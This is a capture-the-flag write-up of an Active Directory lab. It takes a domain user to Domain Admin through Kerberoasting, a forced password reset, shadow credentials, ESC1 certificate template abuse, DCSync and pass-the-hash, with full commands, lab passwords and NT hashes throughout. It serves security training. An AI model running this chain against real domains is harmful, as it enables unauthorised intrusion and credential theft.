# Arasaka (Easy) Writeup

**Difficulty:** Easy
**Target:** 10.1.177.195 (DC01.hacksmarter.local, domain hacksmarter.local)
**Objective:** Escalate from the standard domain user faraday to Domain Admin.

---

## Recon

### Port Scan

Scanned with service and default script detection:

    nmap -sCV 10.1.177.195

The host is a Windows Server 2022 domain controller. Open ports:

    53/tcp    DNS
    88/tcp    Kerberos
    135/tcp   MSRPC
    139/tcp   NetBIOS
    389/tcp   LDAP (domain hacksmarter.local)
    445/tcp   SMB (message signing required)
    464/tcp   kpasswd
    593/tcp   RPC over HTTP
    636/tcp   LDAPS
    3268/tcp  Global Catalog
    3269/tcp  Global Catalog over TLS
    3389/tcp  RDP
    5985/tcp  WinRM

The combination of Kerberos, LDAP, and SMB confirms an Active Directory domain. WinRM and RDP are open, so a valid account with the right group membership can get a shell.

### Account Enumeration

Validated the starting credentials and listed domain users over SMB:

    nxc smb 10.1.177.195 -u faraday -p 'hacksmarter123' --users

The login succeeded and returned 15 accounts. Several had service-style names (alt.svc, kei.svc, Silverhand.svc, Soulkiller.svc), so these were the likely targets for later steps. The usernames were saved to users.txt.

### Kerberoastable Accounts

Requested service tickets for accounts with an SPN set. Any domain user can do this:

    impacket-GetUserSPNs hacksmarter.local/faraday:'hacksmarter123' \
      -dc-ip 10.1.177.195 -request

The only account with an SPN was alt.svc (AI/blackwall.hacksmarter.local). The ticket is encrypted with that account's password, so it can be cracked offline.

---

## Weak Service Account Password (alt.svc)

Saved the TGS hash to alt.svc.hash and cracked it with a wordlist:

    hashcat -m 13100 alt.svc.hash /usr/share/wordlists/rockyou.txt

The mode 13100 selects Kerberos 5 TGS-REP (etype 23). The password cracked almost immediately:

    alt.svc : babygirl1

Validated the credentials:

    nxc smb 10.1.177.195 -u alt.svc -p 'babygirl1'

Note: an early attempt returned a confusing error where the username appeared as the full hash string. NetExec treats a -u value as a username file when a file of that name exists in the current directory. The hash file was named alt.svc, so NetExec read it instead. Renaming the file to alt.svc.hash fixed the problem.

alt.svc could read the SYSVOL and NETLOGON shares but was only a member of Domain Users. WinRM denied it a shell.

---

## ACL Mapping with BloodHound

Collected domain data as alt.svc:

    bloodhound-python -c all -u alt.svc -p 'babygirl1' \
      -d hacksmarter.local -dc DC01.hacksmarter.local -ns 10.1.177.195

The Kerberos attempt fell back to NTLM. The collection still completed.

After loading the data into BloodHound and marking alt.svc as owned, the outbound object control edges showed:

- alt.svc has GenericAll over Yorinobu.
- Yorinobu has GenericWrite over soulkiller.svc.
- Yorinobu is a member of Remote Management Users, so it can log in over WinRM.

The challenge hint confirmed this path.

---

## Password Reset on Yorinobu (GenericAll)

GenericAll allows a password change without knowing the current password:

    bloodyAD --host 10.1.177.195 -d hacksmarter.local \
      -u alt.svc -p babygirl1 set password yorinobu 'Password@9876'

Confirmed access over SMB and WinRM:

    nxc winrm 10.1.177.195 -u yorinobu -p 'Password@9876'

The WinRM check returned Pwn3d!. Opened a shell:

    evil-winrm -i 10.1.177.195 -u yorinobu -p 'Password@9876'

A password reset affects the real account owner. In a production engagement, a less disruptive method would be preferred.

---

## Shadow Credentials on soulkiller.svc (GenericWrite)

Yorinobu's GenericWrite over soulkiller.svc allows writing to its msDS-KeyCredentialLink attribute. This lets an attacker add a key credential and authenticate with it. Certipy automates the whole process:

    certipy-ad shadow auto -u yorinobu@hacksmarter.local \
      -p 'Password@9876' -account soulkiller.svc -dc-ip 10.1.177.195

Certipy added a key credential, authenticated with PKINIT, recovered the NT hash, and removed the added key. The NT hash for soulkiller.svc was:

    f4ab68f27303bcb4024650d8fc5f973a

Because the hash came directly from the authentication, no password cracking was needed. Validated it:

    nxc smb 10.1.177.195 -u soulkiller.svc -H f4ab68f27303bcb4024650d8fc5f973a

The account description, "Certificate management for soulkiller AI," suggested that AD CS was the next step.

---

## ESC1 Certificate Template (AI_Takeover)

Enumerated certificate templates as soulkiller.svc:

    certipy-ad find -vulnerable -u soulkiller.svc@hacksmarter.local \
      -hashes :f4ab68f27303bcb4024650d8fc5f973a \
      -dc-ip 10.1.177.195 -stdout

The template AI_Takeover had these settings:

- Client Authentication enabled
- Enrollee Supplies Subject set
- Enrollment rights granted to soulkiller.svc

Certipy flagged it as ESC1. Any enrolled user can request a certificate for any identity, including a Domain Admin, and then authenticate as that identity.

Requested a certificate with Administrator's UPN:

    certipy-ad req -u soulkiller.svc@hacksmarter.local \
      -hashes :f4ab68f27303bcb4024650d8fc5f973a \
      -dc-ip 10.1.177.195 -target DC01.hacksmarter.local \
      -ca hacksmarter-DC01-CA -template AI_Takeover \
      -upn administrator@hacksmarter.local \
      -dns DC01.hacksmarter.local

The request saved administrator_dc01.pfx. Web enrollment was disabled, so the request went over RPC.

Authenticating with the certificate prompts for an identity. The Administrator identity is option 0. The first attempt selected option 1, which authenticated as the DC01$ machine account instead. Its NT hash was still useful for the next step:

    certipy-ad auth -pfx administrator_dc01.pfx -domain hacksmarter.local -dc-ip 10.1.177.195

---

## DCSync with the Domain Controller Machine Account

Machine accounts on a domain controller hold replication rights, so the DC01$ hash can perform a DCSync:

    impacket-secretsdump -hashes :c50aa81f145bcc3255c0274ed75af492 \
      'hacksmarter.local/DC01$@10.1.177.195' -just-dc-user administrator

This returned Administrator's NT hash:

    4366ec0f86e29be2a4a5e87a1ba922ec

---

## Domain Admin Access

Logged in with the Administrator hash, using pass-the-hash:

    evil-winrm -i 10.1.177.195 -u administrator \
      -H 4366ec0f86e29be2a4a5e87a1ba922ec

---

## Flags

**Root flag:** `fcf1dd0f08d1068a2f151fd2ec5e****`

Located at C:\Users\Administrator\Desktop\root.txt.
![alt text](image-9.png)
